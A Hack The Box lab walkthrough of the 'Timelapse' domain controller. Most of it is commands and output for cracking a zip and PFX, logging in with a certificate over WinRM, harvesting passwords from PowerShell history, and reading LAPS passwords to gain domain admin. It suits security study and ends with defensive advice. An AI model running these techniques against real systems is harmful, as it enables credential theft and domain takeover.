---
title: "Timelapse ⏱️"
date: 2026-12-25
summary: "An easy-difficulty Active Directory lab where a password-protected zip on a guest-readable share holds a certificate that logs in over WinRM, PowerShell history gives up the password for svc_deploy, and ReadLAPSPassword over the domain controller returns the domain Administrator's password."
platforms: ["Hack The Box"]
tags: ["Active Directory"]
difficulty: "Easy"
cover:
  image: "images/machine-card.png"
  alt: "Timelapse machine card"
  hidden: true
---

In this walkthrough, we will be compromising Timelapse, an easy-difficulty Active Directory machine from Hack The Box. The engagement starts with VPN access to a single domain controller and no credentials. A share the guest account can read holds a password-protected zip, and john cracks it to reach a PFX file with a login certificate inside. The PFX password cracks too, and the certificate logs us in over WinRM as `legacyy`. PowerShell history there holds the password for `svc_deploy`, a member of `LAPS_Readers`. That group can read the password LAPS manages on the domain controller, which turns out to be the domain Administrator's.

![Timelapse machine card](images/machine-card.png)

Created by: [ctrlzero](https://app.hackthebox.com/machines/Timelapse)

Let's get started.

## Scope

**Target:** `10.129.227.113`

## RustScan

We start with RustScan to find the open ports quickly. It hands them straight to Nmap, which identifies service versions with `-sV` and runs the default script set with `-sC` to pull banners, certificates, and other details.

```
rustscan -a 10.129.227.113 -- -sC -sV
```

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-25 11:34:05Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: timelapse.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 127
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: timelapse.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 127
5986/tcp  open  ssl/wsmans?   syn-ack ttl 127
| tls-alpn: 
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=dc01.timelapse.htb
| Issuer: commonName=dc01.timelapse.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2021-10-25T14:05:29
| Not valid after:  2022-10-25T14:25:29
| MD5:     e233 a199 4504 0859 013f b9c5 e4f6 91c3
| SHA-1:   5861 acf7 76b8 703f d01e e25d fc7c 9952 a447 7652
| SHA-256: ec04 c023 ef31 4e12 e299 0242 ef00 9045 7626 19ff 2c75 0f04 9779 0f98 118f e81d
|_ssl-date: 2026-12-25T11:35:22+00:00; +7h59m59s from scanner time.
49667/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49673/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
49674/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49695/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Standard domain controller ports across the board. DNS on 53, Kerberos on 88, LDAP on 389, LDAPS on 636, the global catalog on 3268 and 3269, SMB on 445, and WinRM on 5986. That last one is WinRM over HTTPS, and the plain HTTP port, 5985, does not appear. The LDAP banner gives us the domain as `timelapse.htb` and the certificate on 5986 names the host `dc01.timelapse.htb`, so we add both to `/etc/hosts` before continuing.

## SMB Enumeration

With no credentials the cheapest thing to test is anonymous access, so we check it and enumerate shares with NetExec.

```
nxc smb 10.129.227.113 -u 'anonymous' -p '' --shares
```

```
SMB         10.129.227.113  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:timelapse.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.227.113  445    DC01             [+] timelapse.htb\anonymous: (Guest)
SMB         10.129.227.113  445    DC01             [*] Enumerated shares
SMB         10.129.227.113  445    DC01             Share           Permissions     Remark
SMB         10.129.227.113  445    DC01             -----           -----------     ------
SMB         10.129.227.113  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.227.113  445    DC01             C$                              Default share
SMB         10.129.227.113  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.227.113  445    DC01             NETLOGON                        Logon server share 
SMB         10.129.227.113  445    DC01             Shares          READ            
SMB         10.129.227.113  445    DC01             SYSVOL                          Logon server share
```

![Anonymous SMB share enumeration](images/smb-anonymous-shares.png)

*NetExec's anonymous login accepted as a guest session, with READ on the Shares share*

NetExec returns `[+]` but marks the session `(Guest)`, which means DC01 treats it as the guest account rather than as `anonymous`. Guest can read one non-standard share, `Shares`.

## Shell as legacyy (user.txt)

We connect to `Shares` with the same anonymous login.

```
smbclient //10.129.227.113/'Shares' -U 'anonymous%'
```

```
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Mon Oct 25 11:39:15 2021
  ..                                  D        0  Mon Oct 25 11:39:15 2021
  Dev                                 D        0  Mon Oct 25 15:40:06 2021
  HelpDesk                            D        0  Mon Oct 25 11:48:42 2021

                6367231 blocks of size 4096. 1277482 blocks available
smb: \> cd Dev
smb: \Dev\> dir
  .                                   D        0  Mon Oct 25 15:40:06 2021
  ..                                  D        0  Mon Oct 25 15:40:06 2021
  winrm_backup.zip                    A     2611  Mon Oct 25 11:46:42 2021

                6367231 blocks of size 4096. 1277482 blocks available
smb: \Dev\> mget *
Get file winrm_backup.zip? y
getting file \Dev\winrm_backup.zip of size 2611 as winrm_backup.zip (4.0 KiloBytes/sec) (average 4.0 KiloBytes/sec)
```

![smbclient session on Shares](images/smbclient-dev.png)

*smbclient listing winrm_backup.zip in the Dev folder and downloading it*

The share holds two folders, `Dev` and `HelpDesk`. `Dev` contains one file, `winrm_backup.zip`, so we download it. The zip is password-protected, so we use `zip2john` to pull out a hash we can crack offline.

```
zip2john winrm_backup.zip > winrm_hash.txt
```

```
ver 2.0 efh 5455 efh 7875 winrm_backup.zip/legacyy_dev_auth.pfx PKZIP Encr: TS_chk, cmplen=2405, decmplen=2555, crc=12EC5683 ts=72AA cs=72aa type=8
Note: It is normal for some outputs to be very large
```

We run john against the hash with rockyou.

```
john winrm_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 6 OpenMP threads
Note: Passwords longer than 21 [worst case UTF-8] to 63 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
supremelegacy    (winrm_backup.zip/legacyy_dev_auth.pfx)     
1g 0:00:00:00 DONE (2026-12-25 02:25) 7.143g/s 24839Kp/s 24839Kc/s 24839KC/s surkerior..supalove
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

![john cracking the zip](images/john-winrm-zip.png)

*john recovering supremelegacy, the password for winrm_backup.zip*

Cracked. We open the zip in the file manager, choose Extract Here, and enter `supremelegacy` when it asks for the password. That gives us `legacyy_dev_auth.pfx`.

A `.pfx` file holds a certificate and its private key, locked with a password. The pair can log a user in the way a username and password do. We use `pfx2john` to pull out a hash, the same way as the zip.

```
pfx2john legacyy_dev_auth.pfx > dev_hash.txt
```

john gets the same wordlist.

```
john dev_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
Using default input encoding: UTF-8
Loaded 1 password hash (pfx, (.pfx, .p12) [PKCS#12 PBE (SHA1/SHA2) 256/256 AVX2 8x])
Cost 1 (iteration count) is 2000 for all loaded hashes
Cost 2 (mac-type [1:SHA1 224:SHA224 256:SHA256 384:SHA384 512:SHA512]) is 1 for all loaded hashes
Will run 6 OpenMP threads
Note: Passwords longer than 16 [worst case UTF-8] to 48 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
thuglegacy       (legacyy_dev_auth.pfx)     
1g 0:00:00:16 DONE (2026-12-25 02:29) 0.05956g/s 192480p/s 192480c/s 192480C/s thugways..thsco04
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

![john cracking the PFX](images/john-pfx.png)

*john recovering thuglegacy, the password for legacyy_dev_auth.pfx*

Cracked again. First we try the certificate against the domain with Certipy, which uses it to ask for a Kerberos ticket.

```
certipy-ad auth -pfx legacyy_dev_auth.pfx -password 'thuglegacy' -dc-ip 10.129.227.113
```

```
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'legacyy@timelapse.htb'
[*] Using principal: 'legacyy@timelapse.htb'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERROR_CLIENT_NOT_TRUSTED(Reserved for PKINIT)
[-] Use -debug to print a stacktrace
[-] See the wiki for more information
```

![Certipy login refused](images/certipy-pkinit-refused.png)

*Certipy failing to get a Kerberos ticket with legacyy_dev_auth.pfx*

The certificate belongs to `legacyy`, but it is self-signed, so the domain controller does not trust it for a Kerberos login.

WinRM can accept a certificate too, and it keeps its own list of which certificate belongs to which account. The zip was named `winrm_backup.zip` and WinRM is open on 5986, so we try it there.

Evil-WinRM needs the private key and the certificate as separate files, so we pull each one out of the PFX with openssl, starting with the key.

```
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -nodes -out legacyy_dev_auth.key
```

```
Enter Import Password:
```

We enter `thuglegacy` at the prompt, then do the same for the certificate.

```
openssl pkcs12 -in legacyy_dev_auth.pfx -clcerts -nokeys -out legacyy_dev_auth.crt
```

```
Enter Import Password:
```

With both files ready, we log in. `-k` is the key, `-c` is the certificate, and `-S` turns on SSL for 5986.

```
evil-winrm -i timelapse.htb -S -k legacyy_dev_auth.key -c legacyy_dev_auth.crt
```

![Evil-WinRM shell as legacyy](images/user-flag.png)

*The Evil-WinRM session on DC01 as legacyy with user.txt listed on the desktop*

The certificate logs us in as `legacyy`, and `user.txt` is on the desktop.

## Access as svc_deploy

By default, PowerShell keeps a history of the commands a user types at the console, in a file called `ConsoleHost_history.txt` in that user's profile. In the `legacyy` session, we read every copy we have access to.

```
Get-ChildItem C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt -EA SilentlyContinue | % { "==$_"; Get-Content $_ }
```

```
==C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
whoami
ipconfig /all
netstat -ano |select-string LIST
$so = New-PSSessionOption -SkipCACheck -SkipCNCheck -SkipRevocationCheck
$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)
invoke-command -computername localhost -credential $c -port 5986 -usessl -
SessionOption $so -scriptblock {whoami}
get-aduser -filter * -properties *
exit
```

![PowerShell history in legacyy's session](images/ps-history.png)

*legacyy's PowerShell history, with the svc_deploy password in plaintext*

The history holds the password for `svc_deploy` in plaintext. We test it with NetExec.

```
nxc smb 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' --shares
```

```
SMB         10.129.227.113  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:timelapse.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.227.113  445    DC01             [+] timelapse.htb\svc_deploy:E3R$Q62^12p7PLlC%KWaxuaV 
SMB         10.129.227.113  445    DC01             [*] Enumerated shares
SMB         10.129.227.113  445    DC01             Share           Permissions     Remark
SMB         10.129.227.113  445    DC01             -----           -----------     ------
SMB         10.129.227.113  445    DC01             ADMIN$                          Remote Admin
SMB         10.129.227.113  445    DC01             C$                              Default share
SMB         10.129.227.113  445    DC01             IPC$            READ            Remote IPC
SMB         10.129.227.113  445    DC01             NETLOGON        READ            Logon server share 
SMB         10.129.227.113  445    DC01             Shares          READ            
SMB         10.129.227.113  445    DC01             SYSVOL          READ            Logon server share
```

![svc_deploy SMB access](images/svc-deploy-shares.png)

*Validating svc_deploy credentials with NetExec*

The password works.

## BloodHound Enumeration

With a domain credential, we collect BloodHound data. We point NetExec at the DC for DNS with `--dns-server` so the collector can resolve the domain records it asks for.

```
nxc ldap 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' --bloodhound --collection All --dns-server 10.129.227.113
```

```
LDAP        10.129.227.113  389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:timelapse.htb) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.227.113  389    DC01             [+] timelapse.htb\svc_deploy:E3R$Q62^12p7PLlC%KWaxuaV 
LDAP        10.129.227.113  389    DC01             Resolved collection methods: group, acl, container, dcom, rdp, localadmin, trusts, objectprops, psremote, session
LDAP        10.129.227.113  389    DC01             Done in 0M 20S
LDAP        10.129.227.113  389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.129.227.113_2026-12-24_231215_bloodhound.zip
```

We import the data, and BloodHound shows `svc_deploy` as a member of `LAPS_Readers`. That group holds `ReadLAPSPassword` over the domain controller.

![BloodHound svc_deploy path to ReadLAPSPassword](images/bloodhound-svc-deploy-groups.png)

*BloodHound showing svc_deploy in LAPS_Readers, which holds ReadLAPSPassword over DC01*

## Shell as Administrator (root.txt)

LAPS (Local Administrator Password Solution) gives each managed computer its own administrator password, changes it regularly, and stores it in AD. Only accounts with read access can see it, and `svc_deploy` has that access through `LAPS_Readers`. NetExec's `--laps` option reads the password, then tries to log in with it.

```
nxc smb 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' --laps
```

```
SMB         10.129.227.113  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:timelapse.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.227.113  445    DC01             [-] DC01\administrator:ny3dXBw}5@yk7;+a-b5u77Kf STATUS_LOGON_FAILURE
```

![NetExec reading the LAPS password](images/laps-read.png)

*NetExec reading DC01's LAPS password as svc_deploy, then failing to log in as DC01\administrator*

The login fails, but NetExec still prints the password. It tried the password on a local account, `DC01\administrator`. A domain controller uses domain accounts, so we try the same password against the domain.

```
nxc smb 10.129.227.113 -u administrator -p 'ny3dXBw}5@yk7;+a-b5u77Kf'
```

```
SMB         10.129.227.113  445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:timelapse.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.227.113  445    DC01             [+] timelapse.htb\administrator:ny3dXBw}5@yk7;+a-b5u77Kf (Pwn3d!)
```

![Administrator SMB access](images/administrator-smb.png)

*Validating Administrator credentials with NetExec*

It works, so the password LAPS manages on DC01 is the domain Administrator's. NetExec's `(Pwn3d!)` marks administrative access on the host. That host is the domain controller, so we now control the domain.

We log in to DC01 over WinRM.

```
evil-winrm -i 10.129.227.113 -S -u administrator -p 'ny3dXBw}5@yk7;+a-b5u77Kf'
```

![Evil-WinRM shell as Administrator](images/root-flag.png)

*The Evil-WinRM session on DC01 as Administrator with root.txt listed on TRX's desktop*

`root.txt` is on `TRX`'s desktop.

## Final Thoughts

The hardest part was figuring out what to do with the PFX after I tried Certipy and it didn't work. A certificate that fails in one place can still work in another, so it is worth trying every service that accepts one.

Guest and anonymous SMB access should be off everywhere, not just on domain controllers. A PFX that logs in over WinRM is a credential, so it should never sit on a share Guest can read, and a password from a public wordlist does not protect it. A password typed on a command line or saved in a script belongs in a credential prompt or a vault. LAPS held the domain Administrator's password here, so only domain admins should be able to read it.

— 0xB1rd
